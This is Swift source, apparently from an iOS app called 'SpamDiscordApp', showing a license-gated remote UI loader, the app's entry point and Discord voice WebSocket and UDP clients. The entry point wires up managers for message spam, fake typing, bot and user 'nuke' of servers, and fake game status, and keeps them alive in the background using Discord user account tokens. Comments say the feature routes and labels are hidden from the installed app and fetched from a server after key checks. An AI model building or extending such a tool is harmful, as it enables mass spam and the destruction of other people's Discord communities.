// - Khi mới cài app: 0 tab, 0 tên ứng dụng, 0 thông tin Admin, 0 nhãn tính năng trong RAM.
// - Chỉ sau khi xác thực Key + Lớp 4 X-QT-Proof mới tải gói giao diện/thông tin từ server.
// - KHÔNG BAO GIỜ chứa Discord API, Route, Header hay tham số chức năng (mỗi chức năng
//   vẫn phải xác thực riêng qua /feature-auth khi sử dụng).

@MainActor
final class RemoteUIBundleVault: ObservableObject {
    static let shared = RemoteUIBundleVault()

    @Published private(set) var bundle: RemoteUIBundleDTO? = nil
    @Published private(set) var isDownloading: Bool = false
    @Published private(set) var downloadProgress: Double = 0.0
    @Published private(set) var downloadPhaseText: String = ""
    @Published private(set) var downloadError: String? = nil

    private var dynamicBundleRoute: String? = nil

    private init() {}

    var isProvisioned: Bool {
        guard let b = bundle, let t = b.tabs, !t.isEmpty else { return false }
        return true
    }

    var tabs: [RemoteUITabDTO] { bundle?.tabs ?? [] }

    func tab(index: Int) -> RemoteUITabDTO? {
        tabs.first(where: { $0.index == index })
    }

    var appName: String { bundle?.app_name ?? "" }
    var appTagline: String { bundle?.app_tagline ?? "" }
    var aboutTitle: String { bundle?.about_title ?? "" }
    var aboutDescription: String { bundle?.about_description ?? "" }
    var adminSectionTitle: String { bundle?.admin_section_title ?? "" }
    var adminSectionDesc: String { bundle?.admin_section_desc ?? "" }
    var adminHandle: String { bundle?.admin_handle ?? "" }
    var supportTitle: String { bundle?.support_title ?? "" }
    var supportSubtitle: String { bundle?.support_subtitle ?? "" }
    var previewBrandTitle: String { bundle?.now_playing_preview_title ?? appName }
    var nowPlayingLegends: [RemoteUILegendDTO] { bundle?.now_playing_legends ?? [] }
    var featureLabels: [String: String] { bundle?.feature_labels ?? [:] }

    func setBundleRoute(_ route: String?) {
        guard let r = route?.trimmingCharacters(in: .whitespacesAndNewlines), !r.isEmpty else { return }
        dynamicBundleRoute = r
    }

    func applyBundle(_ dto: RemoteUIBundleDTO) {
        self.bundle = dto
        self.downloadError = nil
        self.downloadProgress = 1.0
    }

    func clearAll() {
        bundle = nil
        dynamicBundleRoute = nil
        isDownloading = false
        downloadProgress = 0.0
        downloadPhaseText = ""
        downloadError = nil
    }

    func provisionIfNeeded(force: Bool = false) async -> Bool {
        if isProvisioned && !force { return true }
        guard !isDownloading else { return false }
        guard let key = LicenseManager.shared.licenseKey, !key.isEmpty else {
            clearAll()
            return false
        }

        isDownloading = true
        downloadError = nil
        downloadProgress = 0.18
        downloadPhaseText = "Đang xác thực phiên bảo mật..."
        defer { isDownloading = false }

        if dynamicBundleRoute == nil {
            await LicenseManager.shared.refreshStatus(force: true)
        }
        guard let endpoint = dynamicBundleRoute, !endpoint.isEmpty else {
            downloadError = "Chưa nhận được kênh tải giao diện từ máy chủ."
            return false
        }

        do {
            downloadProgress = 0.48
            downloadPhaseText = "Đang tải giao diện & thông tin từ máy chủ..."
            let payload: [String: Any] = [
                "license_key": key,
                "machine_id": MachineID.get(),
                "integrity": AppIntegrityAuditor.shared.collectReport().payload,
                "install_info": InstalledAppSignatureInfo.current().payload
            ]
            var resp: RemoteUIBundleResponseDTO = try await SecureAPIClient.shared.sendEncryptedRequest(
                endpoint: endpoint,
                bodyDict: payload,
                requireLayer4Proof: true
            )
            if resp.session_expired == true {
                await LicenseManager.shared.refreshStatus(force: true)
                resp = try await SecureAPIClient.shared.sendEncryptedRequest(
                    endpoint: endpoint,
                    bodyDict: payload,
                    requireLayer4Proof: true
                )
            }
            if resp.cracked == true {
                clearAll()
                downloadError = resp.error ?? "Phiên xác thực không hợp lệ."
                return false
            }
            guard resp.valid == true, let downloaded = resp.ui_bundle, !(downloaded.tabs ?? []).isEmpty else {
                downloadError = resp.error ?? "Không thể tải gói giao diện từ máy chủ."
                return false
            }

            downloadProgress = 0.85
            downloadPhaseText = "Đang khởi tạo không gian làm việc..."
            if let af = resp.allowed_features {
                LicenseManager.shared.applyAllowedFeatures(af, label: resp.allowed_features_label)
            }
            if let ota = resp.ota_update {
                LiveUpdateManager.shared.ingestServerManifest(ota)
            }
            try? await Task.sleep(nanoseconds: 180_000_000)

            self.bundle = downloaded
            self.downloadProgress = 1.0
            self.downloadPhaseText = "Hoàn tất!"
            return true
        } catch {
            downloadError = "Lỗi tải giao diện: \(error.localizedDescription)"
            return false
        }
    }
}

// (CrackedView, LoadingView, LockView, LicenseAdminInfoView, AboutView -> ModernViews.swift)

// ==========================================
// MARK: - APP ENTRY
// ==========================================
@main
struct SpamDiscordApp: App {
    @StateObject private var app = AppState()
    @StateObject private var bot = BotManager()
    @StateObject private var userNuke = UserNukeManager()
    @StateObject private var license = LicenseManager.shared
    @StateObject private var uiVault = RemoteUIBundleVault.shared
    @StateObject private var voiceRoom = VoiceRoomManager.shared
    @StateObject private var musicStream = MusicStreamManager.shared
    @StateObject private var fakeGame = FakeGameManager.shared
    @StateObject private var autoQuest = DiscordAutoQuestManager.shared
    @Environment(\.scenePhase) private var scenePhase

    var body: some Scene {
        WindowGroup {
            Group {
                switch license.status {
                case .valid:
                    if license.isPermitReady && uiVault.isProvisioned {
                        ZStack(alignment: .top) {
                            MainTabView()
                                .environmentObject(app)
                                .environmentObject(bot)
                                .environmentObject(userNuke)
                                .environmentObject(license)
                                .environmentObject(voiceRoom)
                                .environmentObject(musicStream)
                                .environmentObject(fakeGame)

                            if license.isRevalidatingOnResume {
                                HStack(spacing: 8) {
                                    ProgressView().scaleEffect(0.75).tint(.white)
                                    Text("Đang xác thực lại bản quyền...")
                                        .font(.caption.bold())
                                        .foregroundColor(.white)
                                }
                                .padding(.horizontal, 14)
                                .padding(.vertical, 8)
                                .background(Color.indigo.opacity(0.92), in: Capsule())
                                .shadow(color: .black.opacity(0.25), radius: 10, y: 4)
                                .padding(.top, 8)
                                .transition(.move(edge: .top).combined(with: .opacity))
                            }
                        }
                        .animation(.easeInOut(duration: 0.2), value: license.isRevalidatingOnResume)
                    } else if license.isPermitReady {
                        CloudProvisioningView()
                            .environmentObject(license)
                    } else {
                        LoadingView().environmentObject(license)
                    }
                case .checking:
                    LoadingView().environmentObject(license)
                case .cracked(let reason):
                    CrackedView(message: reason).environmentObject(license)
                case .notActivated, .expired, .invalid:
                    LockView().environmentObject(license)
                }
            }
            .universalKeyboardDismiss()
            .onChange(of: scenePhase) { phase in
                switch phase {
                case .active:
                    Task { @MainActor in await license.verifyOnForegroundResume() }
                    voiceRoom.setAppInBackground(false)
                    if app.isSending, license.isUnlocked {
                        BackgroundManager.shared.start(tag: "spam")
                    }
                    if app.isStandaloneTyping, license.isUnlocked {
                        BackgroundManager.shared.start(tag: "fakeTyping")
                    }
                    if voiceRoom.isRunning {
                        BackgroundManager.shared.start(tag: "treo")
                    }
                    if musicStream.isPlaying {
                        BackgroundManager.shared.start(tag: "music")
                    }
                    if fakeGame.isRunningStandalone {
                        BackgroundManager.shared.start(tag: "fakeGame")
                    }
                    if autoQuest.isRunning {
                        BackgroundManager.shared.start(tag: "autoQuest")
                    }
                    if bot.isNuking {
                        BackgroundManager.shared.start(tag: "botNuke")
                    }
                    if userNuke.isNuking {
                        BackgroundManager.shared.start(tag: "userNuke")
                    }
                    NowPlayingHelper.shared.refreshNowPlaying()
                case .background, .inactive:
                    if voiceRoom.isRunning || musicStream.isPlaying || fakeGame.isRunningStandalone || autoQuest.isRunning || app.isSending || app.isStandaloneTyping || bot.isNuking || userNuke.isNuking || BackgroundManager.shared.isKeepAliveActive {
                        BackgroundManager.shared.ensureRunning()
                        NowPlayingHelper.shared.refreshNowPlaying()
                    }
                    if phase == .background {
                        voiceRoom.setAppInBackground(true)
                        var activeScopes: Set<FeatureScope> = []
                        if voiceRoom.isRunning { activeScopes.insert(.voice) }
                        if musicStream.isPlaying { activeScopes.insert(.music) }
                        if TreoRoomLiveMicManager.shared.isEnabled || (musicStream.isPlaying && musicStream.sourceMode.usesMicrophone) {
                            activeScopes.insert(.liveMic)
                        }
                        if fakeGame.isRunningStandalone { activeScopes.insert(.fakeGame) }
                        if autoQuest.isRunning { activeScopes.insert(.autoQuest) }
                        if UserSupportManager.shared.hasActiveOpenTicket { activeScopes.insert(.support) }
                        if app.isSending {
                            activeScopes.insert(app.spamMode == .treoNgon ? .treoNgon : .spam)
                            if app.useFakeTyping { activeScopes.insert(.fakeTyping) }
                        }
                        if app.isStandaloneTyping { activeScopes.insert(.fakeTyping) }
                        if MultiTaskCoordinator.shared.isParallelActive { activeScopes.insert(.multiTask) }
                        if bot.isNuking { activeScopes.insert(.botNuke) }
                        if userNuke.isNuking { activeScopes.insert(.userNuke) }
                        license.markDidEnterBackground(activeScopes: activeScopes)
                    }
                @unknown default:
                    break
                }
            }
            .onChange(of: license.isUnlocked) { unlocked in
                if unlocked {
                    Task { @MainActor in await app.syncExistingTokensIfNeeded() }
                } else {
                    app.stopSending()
                    app.stopStandaloneTyping()
                    bot.stopNuke()
                    userNuke.stop()
                    voiceRoom.stopTreo()
                    musicStream.stop()
                    fakeGame.stopStandalone()
                    autoQuest.stop()
                    MultiTaskCoordinator.shared.clearAll()
                    BackgroundManager.shared.stopAll()
                    NowPlayingHelper.shared.stop()
                }
            }
        }
    }
}

// (MainTabView, NukeTabView, EmptyStateView, TokenListView, AddTokenSheet, SpamView, ChannelListView, SendView, BotNukeView, UserNukeView, NukeConfigSheet, StatCard -> ModernViews.swift)

// ==============================================================================
// MARK: - DISCORD VOICE GATEWAY & XẢ MIC VIP & TREO ROOM 24/7 (MAKE SUPER VIP)
// ==============================================================================

// MARK: - HELPER: DNS HOST RESOLUTION & GUILD ID FETCH
func resolveHostToIPv4(_ host: String) -> String? {
    var hints = addrinfo()
    hints.ai_family = AF_INET
    hints.ai_socktype = SOCK_DGRAM
    hints.ai_protocol = IPPROTO_UDP

    var res: UnsafeMutablePointer<addrinfo>?
    if getaddrinfo(host, nil, &hints, &res) == 0, let first = res {
        defer { freeaddrinfo(res) }
        let sockaddrIn = first.pointee.ai_addr.withMemoryRebound(to: sockaddr_in.self, capacity: 1) { $0.pointee }
        var addrCopy = sockaddrIn.sin_addr
        var ipBuf = [CChar](repeating: 0, count: Int(INET_ADDRSTRLEN))
        if inet_ntop(AF_INET, &addrCopy, &ipBuf, socklen_t(INET_ADDRSTRLEN)) != nil {
            return String(cString: ipBuf)
        }
    }
    return nil
}

func fetchGuildIdForChannel(token: String, channelId: String, scope: FeatureScope = .voice) async -> String? {
    guard SecurityGuard.shared.verifyExecutionPermit(),
          let url = RemoteFeatureVault.shared.makeURL(scope: scope, route: \.channel, replacements: ["channel_id": channelId]) else { return nil }
    let cleanTok = sanitizeDiscordToken(token)
    await DiscordTokenSessionPool.shared.ensureWarmedUp(for: cleanTok, scope: scope)
    var req = URLRequest(url: url)
    req.timeoutInterval = 12
    req.assumesHTTP3Capable = false
    var headers = RemoteFeatureVault.shared.desktopHeaders(scope: scope, token: cleanTok, includeContentType: false)
    if headers.isEmpty {
        headers = RemoteFeatureVault.shared.mobileHeaders(scope: scope, token: cleanTok, includeContentType: false)
    }
    if headers.isEmpty {
        headers = RemoteFeatureVault.shared.basicAuthHeaders(scope: scope, token: cleanTok)
    }
    for (k, v) in headers {
        if k.lowercased() == "content-type" { continue }
        req.setValue(v, forHTTPHeaderField: k)
    }
    DiscordTokenSessionPool.shared.applyCookies(to: &req, for: cleanTok)
    let sess = DiscordTokenSessionPool.shared.session(for: cleanTok)
    do {
        let (data, resp) = try await sess.data(for: req)
        DiscordTokenSessionPool.shared.ingestResponse(resp, for: cleanTok)
        if let http = resp as? HTTPURLResponse, http.statusCode == 200 {
            if let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
                return json["guild_id"] as? String
            }
        }
    } catch {
        return nil
    }
    return nil
}

/// Chuẩn hóa Voice Endpoint đầu vào: chỉ cắt khoảng trắng thừa, TUYỆT ĐỐI GIỮ NGUYÊN subpath & query (VD: seas.discord.media:443/<route>)
/// và giữ nguyên cổng riêng (:2048, :2053, :2083...); việc chuẩn hóa scheme/cổng mặc định/query do voiceWebSocketURLCandidates đảm nhiệm bằng URLComponents.
func cleanVoiceEndpoint(_ endpoint: String) -> String {
    var ep = endpoint.trimmingCharacters(in: .whitespacesAndNewlines)
    if ep.hasPrefix("wss://") { ep = String(ep.dropFirst(6)) }
    else if ep.hasPrefix("ws://") { ep = String(ep.dropFirst(5)) }
    else if ep.hasPrefix("https://") { ep = String(ep.dropFirst(8)) }
    else if ep.hasPrefix("http://") { ep = String(ep.dropFirst(7)) }
    return ep.trimmingCharacters(in: .whitespacesAndNewlines)
}

enum DiscordVoiceWSEvent: Sendable {
    case text(String)
    case binary(Data)
    case info(String)
    case closed(Int, String)
    case failed(String)
}

/// WebSocket đa tầng + tự động xoay ứng viên URL dành riêng cho Discord Voice/Stream Gateway:
/// - Lớp 1 (Chính): URLSessionWebSocketTask(with: URLRequest) — hỗ trợ trọn vẹn subpath/query/Hotspot/Proxy/NAT64 và đọc chính xác HTTP status + Server header.
/// - Lớp 2 (Dự phòng giao thức): Network.framework NWConnection + NWProtocolWebSocket (HTTP/1.1 thuần không permessage-deflate) khi URLSession gặp lỗi bắt tay không phải 404.
/// - Tự động chuyển ngay sang ứng viên URL kế tiếp (bật/tắt "/" cuối subpath hoặc giữ :443) khi server trả HTTP 404 trước khung đầu tiên (không mất chu kỳ rời/vào lại phòng).
final class DiscordVoiceWebSocket: NSObject, URLSessionWebSocketDelegate, @unchecked Sendable {
    private enum TransportKind {
        case urlSession
        case nwConnection
    }

    private struct Attempt {
        let transport: TransportKind
        let url: URL
    }

    let events: AsyncStream<DiscordVoiceWSEvent>
    private let continuation: AsyncStream<DiscordVoiceWSEvent>.Continuation

    private let attempts: [Attempt]
    private let headers: [(name: String, value: String)]
    private let queue = DispatchQueue(label: "QT.VoiceWS.NW", qos: .userInitiated)
    private let lock = NSLock()

    private var currentAttemptIndex = 0
    private var nwConn: NWConnection?
    private var urlSession: URLSession?
    private var urlTask: URLSessionWebSocketTask?
    private var urlReceiveTask: Task<Void, Never>?

    private var isClosed = false
    private var receivedAnyFrame = false
    private var didFinishTerminal = false

    convenience init(url: URL, headers: [(name: String, value: String)]) {
        self.init(urls: [url], headers: headers)
    }

    init(urls: [URL], headers: [(name: String, value: String)]) {
        var built: [Attempt] = []
        for u in urls {
            built.append(Attempt(transport: .urlSession, url: u))
            built.append(Attempt(transport: .nwConnection, url: u))
        }
        self.attempts = built
        self.headers = headers
        var capturedCont: AsyncStream<DiscordVoiceWSEvent>.Continuation!
        self.events = AsyncStream<DiscordVoiceWSEvent> { capturedCont = $0 }
        self.continuation = capturedCont
        super.init()
    }

    func connect() {
        lock.lock()
        let closed = isClosed
        let empty = attempts.isEmpty
        if empty && !didFinishTerminal { didFinishTerminal = true }
        lock.unlock()
        guard !closed else { return }
        if empty {
            continuation.yield(.failed("Không có URL Voice Gateway hợp lệ"))
            continuation.finish()
            return
        }
        startAttempt(at: 0)
    }

    private func startAttempt(at idx: Int) {
        guard idx >= 0 && idx < attempts.count else { return }
        let attempt = attempts[idx]
        lock.lock()
        guard !isClosed else { lock.unlock(); return }
        currentAttemptIndex = idx
        lock.unlock()

        switch attempt.transport {
        case .urlSession:
            startURLSessionAttempt(attempt: attempt, index: idx)
        case .nwConnection:
            startNWAttempt(attempt: attempt, index: idx)
        }
    }

    private func routeLabel(for url: URL) -> String {
        let p = url.path.isEmpty ? "/" : url.path
        if let q = url.query, !q.isEmpty {
            return "\(p)?\(q)"
        }
        return p
    }

    private enum FailureOutcome {
        case ignore
        case advance(nextIndex: Int, nextAttempt: Attempt)
        case terminal(String)
    }

    private func decideFailureOutcome(
        expectedIndex: Int,
        expectedConn: NWConnection?,
        expectedTask: URLSessionWebSocketTask?,
        reason: String,
        skipSameURL: Bool
    ) -> FailureOutcome {
        var oldConn: NWConnection?
        var oldTask: URLSessionWebSocketTask?
        var oldSess: URLSession?
        var oldRecv: Task<Void, Never>?

        lock.lock()
        let stillOwner: Bool
        if let ec = expectedConn {
            stillOwner = !isClosed && !didFinishTerminal && (nwConn === ec) && (currentAttemptIndex == expectedIndex)
        } else if let et = expectedTask {
            stillOwner = !isClosed && !didFinishTerminal && (urlTask === et) && (currentAttemptIndex == expectedIndex)
        } else {
            stillOwner = false
        }
        guard stillOwner else {
            lock.unlock()
            return .ignore
        }

        oldConn = nwConn; nwConn = nil
        oldTask = urlTask; urlTask = nil
        oldSess = urlSession; urlSession = nil
        oldRecv = urlReceiveTask; urlReceiveTask = nil

        var nextIdx: Int? = nil
        if !receivedAnyFrame {
            let failedURLStr = attempts[expectedIndex].url.absoluteString
            var cand = expectedIndex + 1
            while cand < attempts.count {
                if skipSameURL && attempts[cand].url.absoluteString == failedURLStr {
                    cand += 1
                    continue
                }
                nextIdx = cand
                break
            }
        }

        if let ni = nextIdx {
            currentAttemptIndex = ni
            lock.unlock()
            oldConn?.stateUpdateHandler = nil
            oldConn?.cancel()
            oldRecv?.cancel()
            oldTask?.cancel(with: .goingAway, reason: nil)
            oldSess?.invalidateAndCancel()
            return .advance(nextIndex: ni, nextAttempt: attempts[ni])
        } else {
            didFinishTerminal = true
            lock.unlock()
            oldConn?.stateUpdateHandler = nil
            oldConn?.cancel()
            oldRecv?.cancel()
            oldTask?.cancel(with: .goingAway, reason: nil)
            oldSess?.invalidateAndCancel()
            return .terminal(reason)
        }
    }

    private func handleFailureOutcome(_ outcome: FailureOutcome, reason: String) {
        switch outcome {
        case .ignore:
            break
        case .advance(let nextIdx, let nextAttempt):
            let kindLabel = (nextAttempt.transport == .nwConnection) ? "NW-HTTP/1.1" : "URLSession"
            continuation.yield(.info("🔄 Thử tuyến dự phòng [\(kindLabel)] \(nextAttempt.url.absoluteString) (sau lỗi: \(reason))..."))
            startAttempt(at: nextIdx)
        case .terminal(let finalReason):
            continuation.yield(.failed(finalReason))
            continuation.finish()
        }
    }

    private func startNWAttempt(attempt: Attempt, index: Int) {
        let url = attempt.url
        let params: NWParameters = (url.scheme?.lowercased() == "ws") ? .tcp : .tls
        let wsOpts = NWProtocolWebSocket.Options()
        wsOpts.autoReplyPing = true
        wsOpts.maximumMessageSize = 32 * 1024 * 1024
        if !headers.isEmpty {
            wsOpts.setAdditionalHeaders(headers)
        }
        params.defaultProtocolStack.applicationProtocols.insert(wsOpts, at: 0)

        let conn = NWConnection(to: .url(url), using: params)
        lock.lock()
        guard !isClosed && currentAttemptIndex == index else {
            lock.unlock()
            conn.cancel()
            return
        }
        self.nwConn = conn
        lock.unlock()

        conn.stateUpdateHandler = { [weak self, weak conn] state in
            guard let self = self, let c = conn else { return }
            self.lock.lock()
            let active = !self.isClosed && (self.nwConn === c) && (self.currentAttemptIndex == index)
            self.lock.unlock()
            guard active else { return }

            switch state {
            case .ready:
                self.receiveNextNWMessage(conn: c, index: index, url: url)
            case .waiting(let err):
                let reason = "NW waiting (\(self.routeLabel(for: url))): \(err.localizedDescription)"
                let outcome = self.decideFailureOutcome(expectedIndex: index, expectedConn: c, expectedTask: nil, reason: reason, skipSameURL: false)
                self.handleFailureOutcome(outcome, reason: reason)
            case .failed(let err):
                let reason = "NW failed (\(self.routeLabel(for: url))): \(err.localizedDescription)"
                let outcome = self.decideFailureOutcome(expectedIndex: index, expectedConn: c, expectedTask: nil, reason: reason, skipSameURL: false)
                self.handleFailureOutcome(outcome, reason: reason)
            default:
                break
            }
        }
        conn.start(queue: queue)
    }

    private func receiveNextNWMessage(conn: NWConnection, index: Int, url: URL) {
        conn.receiveMessage { [weak self, weak conn] content, context, _, error in
            guard let self = self, let c = conn else { return }
            self.lock.lock()
            let active = !self.isClosed && (self.nwConn === c) && (self.currentAttemptIndex == index)
            self.lock.unlock()
            guard active else { return }

            if let err = error {
                let reason = "NW recv (\(self.routeLabel(for: url))): \(err.localizedDescription)"
                let outcome = self.decideFailureOutcome(expectedIndex: index, expectedConn: c, expectedTask: nil, reason: reason, skipSameURL: false)
                self.handleFailureOutcome(outcome, reason: reason)
                return
            }

            if let ctx = context,
               let meta = ctx.protocolMetadata(definition: NWProtocolWebSocket.definition) as? NWProtocolWebSocket.Metadata {
                switch meta.opcode {
                case .text:
                    self.markFrameReceived()
                    if let data = content, let text = String(data: data, encoding: .utf8) {
                        self.continuation.yield(.text(text))
                    }
                case .binary:
                    self.markFrameReceived()
                    if let data = content {
                        self.continuation.yield(.binary(data))
                    }
                case .close:
                    var codeInt = 1000
                    switch meta.closeCode {
                    case .protocolCode(let p): codeInt = Int(p.rawValue)
                    case .applicationCode(let a): codeInt = Int(a)
                    case .privateCode(let p): codeInt = Int(p)
                    @unknown default: codeInt = 1000
                    }
                    let reasonStr = content.flatMap { String(data: $0, encoding: .utf8) } ?? ""
                    self.lock.lock()
                    let shouldEmit = !self.isClosed && !self.didFinishTerminal && (self.nwConn === c)
                    if shouldEmit {
                        self.didFinishTerminal = true
                        self.nwConn = nil
                    }
                    self.lock.unlock()
                    c.stateUpdateHandler = nil
                    c.cancel()
                    if shouldEmit {
                        self.continuation.yield(.closed(codeInt, reasonStr))
                        self.continuation.finish()
                    }
                    return
                default:
                    break
                }
            } else if let data = content, !data.isEmpty {
                self.markFrameReceived()
                if let text = String(data: data, encoding: .utf8) {
                    self.continuation.yield(.text(text))
                }
            }

            self.lock.lock()
            let keepGoing = !self.isClosed && (self.nwConn === c) && (self.currentAttemptIndex == index)
            self.lock.unlock()
            if keepGoing {
                self.receiveNextNWMessage(conn: c, index: index, url: url)
            }
        }
    }

    private func startURLSessionAttempt(attempt: Attempt, index: Int) {
        let url = attempt.url
        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 15
        cfg.timeoutIntervalForResource = 604800
        cfg.httpShouldUsePipelining = false
        let sess = URLSession(configuration: cfg, delegate: self, delegateQueue: nil)

        var req = URLRequest(url: url)
        req.timeoutInterval = 15
        for (k, v) in headers {
            req.setValue(v, forHTTPHeaderField: k)
        }
        let task = sess.webSocketTask(with: req)
        task.maximumMessageSize = 32 * 1024 * 1024

        lock.lock()
        guard !isClosed && currentAttemptIndex == index else {
            lock.unlock()
            sess.invalidateAndCancel()
            return
        }
        self.urlSession = sess
        self.urlTask = task
        lock.unlock()

        task.resume()
        let rTask = Task { [weak self, weak task] in
            guard let self = self, let t = task else { return }
            do {
                while !Task.isCancelled {
                    let msg = try await t.receive()
                    self.markFrameReceived()
                    switch msg {
                    case .string(let s):
                        self.continuation.yield(.text(s))
                    case .data(let d):
                        self.continuation.yield(.binary(d))
                    @unknown default:
                        break
                    }
                }
            } catch {
                let httpResp = t.response as? HTTPURLResponse
                let httpCode = httpResp?.statusCode
                let srv = httpResp?.value(forHTTPHeaderField: "Server")?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
                let route = self.routeLabel(for: url)
                let detail: String
                if let code = httpCode {
                    let srvPart = srv.isEmpty ? "" : " [\(srv)]"
                    detail = "HTTP \(code)\(srvPart) (\(route)): \(error.localizedDescription)"
                } else {
                    detail = "(\(route)): \(error.localizedDescription)"
                }
                let outcome = self.decideFailureOutcome(
                    expectedIndex: index,
                    expectedConn: nil,
                    expectedTask: t,
                    reason: detail,
                    skipSameURL: (httpCode == 404)
                )
                self.handleFailureOutcome(outcome, reason: detail)
            }
        }
        assignURLReceiveTask(rTask, expectedTask: task)
    }

    private func assignURLReceiveTask(_ rTask: Task<Void, Never>, expectedTask: URLSessionWebSocketTask) {
        lock.lock()
        if !isClosed && urlTask === expectedTask {
            self.urlReceiveTask = rTask
        } else {
            lock.unlock()
            rTask.cancel()
            return
        }
        lock.unlock()
    }

    private func markFrameReceived() {
        lock.lock()
        receivedAnyFrame = true
        lock.unlock()
    }

    func sendText(_ text: String) {
        guard let data = text.data(using: .utf8) else { return }
        lock.lock()
        let closed = isClosed
        let conn = nwConn
        let task = urlTask
        lock.unlock()
        guard !closed else { return }

        if let conn = conn {
            let meta = NWProtocolWebSocket.Metadata(opcode: .text)
            let ctx = NWConnection.ContentContext(identifier: "wsText", metadata: [meta])
            conn.send(content: data, contentContext: ctx, isComplete: true, completion: .contentProcessed { _ in })
        } else if let task = task {
            Task { try? await task.send(.string(text)) }
        }
    }

    func sendBinary(_ data: Data) {
        lock.lock()
        let closed = isClosed
        let conn = nwConn
        let task = urlTask
        lock.unlock()
        guard !closed else { return }

        if let conn = conn {
            let meta = NWProtocolWebSocket.Metadata(opcode: .binary)
            let ctx = NWConnection.ContentContext(identifier: "wsBinary", metadata: [meta])
            conn.send(content: data, contentContext: ctx, isComplete: true, completion: .contentProcessed { _ in })
        } else if let task = task {
            Task { try? await task.send(.data(data)) }
        }
    }

    func urlSession(_ session: URLSession, webSocketTask: URLSessionWebSocketTask, didCloseWith closeCode: URLSessionWebSocketTask.CloseCode, reason: Data?) {
        let reasonStr = reason.flatMap { String(data: $0, encoding: .utf8) } ?? ""
        lock.lock()
        let shouldEmit = !isClosed && (urlTask === webSocketTask) && !didFinishTerminal
        if shouldEmit { didFinishTerminal = true }
        lock.unlock()
        if shouldEmit {
            continuation.yield(.closed(closeCode.rawValue, reasonStr))
            continuation.finish()
        }
    }

    func close() {
        lock.lock()
        let wasClosed = isClosed
        isClosed = true
        didFinishTerminal = true
        let conn = nwConn; nwConn = nil
        let task = urlTask; urlTask = nil
        let sess = urlSession; urlSession = nil
        let rTask = urlReceiveTask; urlReceiveTask = nil
        lock.unlock()

        if !wasClosed {
            continuation.finish()
        }
        conn?.stateUpdateHandler = nil
        conn?.cancel()
        rTask?.cancel()
        task?.cancel(with: .goingAway, reason: nil)
        sess?.invalidateAndCancel()
    }

    deinit {
        close()
    }
}

/// Trích xuất User ID snowflake trực tiếp từ Token Discord (phần Base64 đầu tiên)
func extractUserId(from token: String) -> String? {
    let parts = token.components(separatedBy: ".")
    guard let first = parts.first, !first.isEmpty else { return nil }
    var base64 = first.replacingOccurrences(of: "-", with: "+").replacingOccurrences(of: "_", with: "/")
    while base64.count % 4 != 0 { base64.append("=") }
    if let data = Data(base64Encoded: base64),
       let idStr = String(data: data, encoding: .utf8),
       !idStr.isEmpty, idStr.allSatisfy({ $0.isNumber }) {
        return idStr
    }
    return nil
}

// MARK: - DISCORD VOICE UDP CLIENT & PROTOCOL HANDSHAKE (DUAL-STACK IPv4 + IPv6 NAT64)
final class DiscordVoiceUDPClient {
    private let lock = NSLock()
    private var sockfd: Int32 = -1
    private var serverAddrStorage: sockaddr_storage?
    private var serverAddrLen: socklen_t = 0
    private(set) var isConnected = false

    func connect(ip: String, port: UInt16) -> Bool {
        close()

        var hints = addrinfo()
        hints.ai_family = AF_UNSPEC // Hỗ trợ cả Wi-Fi IPv4 lẫn mạng di động 4G/5G IPv6 NAT64 (Viettel/Vina/Mobi)
        hints.ai_socktype = SOCK_DGRAM
        hints.ai_protocol = IPPROTO_UDP

        var res: UnsafeMutablePointer<addrinfo>?
        let portStr = String(port)
        let gaiErr = getaddrinfo(ip, portStr, &hints, &res)

        var openedFd: Int32 = -1
        var resolvedStorage = sockaddr_storage()
        var resolvedLen: socklen_t = 0

        if gaiErr == 0, let head = res {
            defer { freeaddrinfo(head) }
            var cur: UnsafeMutablePointer<addrinfo>? = head
            while let ai = cur {
                let fd = socket(ai.pointee.ai_family, ai.pointee.ai_socktype, ai.pointee.ai_protocol)
                if fd >= 0, let sa = ai.pointee.ai_addr,
                   Int(ai.pointee.ai_addrlen) <= MemoryLayout<sockaddr_storage>.size {
                    var tv = timeval(tv_sec: 2, tv_usec: 0)
                    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, socklen_t(MemoryLayout<timeval>.size))
                    var sndBuf: Int32 = 512 * 1024
                    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sndBuf, socklen_t(MemoryLayout<Int32>.size))
                    var noSigPipe: Int32 = 1
                    setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &noSigPipe, socklen_t(MemoryLayout<Int32>.size))

                    withUnsafeMutableBytes(of: &resolvedStorage) { dst in
                        let src = UnsafeRawBufferPointer(start: sa, count: Int(ai.pointee.ai_addrlen))
                        dst.copyMemory(from: src)
                    }
                    resolvedLen = ai.pointee.ai_addrlen
                    openedFd = fd
                    break
                } else if fd >= 0 {
                    Darwin.close(fd)
                }
                cur = ai.pointee.ai_next
            }
        }

        // Fallback IPv4 truyền thống nếu getaddrinfo không mở được socket
        if openedFd < 0 {
            let fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP)
            guard fd >= 0 else { return false }

            var tv = timeval(tv_sec: 2, tv_usec: 0)
            setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, socklen_t(MemoryLayout<timeval>.size))
            var sndBuf: Int32 = 512 * 1024
            setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sndBuf, socklen_t(MemoryLayout<Int32>.size))
            var noSigPipe: Int32 = 1
            setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &noSigPipe, socklen_t(MemoryLayout<Int32>.size))

            var addr = sockaddr_in()
            addr.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
            addr.sin_family = sa_family_t(AF_INET)
            addr.sin_port = port.bigEndian

            if inet_pton(AF_INET, ip, &addr.sin_addr) <= 0 {
                if let resolved = resolveHostToIPv4(ip) {
                    inet_pton(AF_INET, resolved, &addr.sin_addr)
                } else {
                    Darwin.close(fd)
                    return false
                }
            }

            withUnsafeMutableBytes(of: &resolvedStorage) { dst in
                withUnsafeBytes(of: &addr) { src in
                    dst.copyMemory(from: src)
                }
            }
            resolvedLen = socklen_t(MemoryLayout<sockaddr_in>.size)
            openedFd = fd
        }

        lock.lock()
        self.sockfd = openedFd
        self.serverAddrStorage = resolvedStorage
        self.serverAddrLen = resolvedLen
        self.isConnected = true
        lock.unlock()
        return true
    }

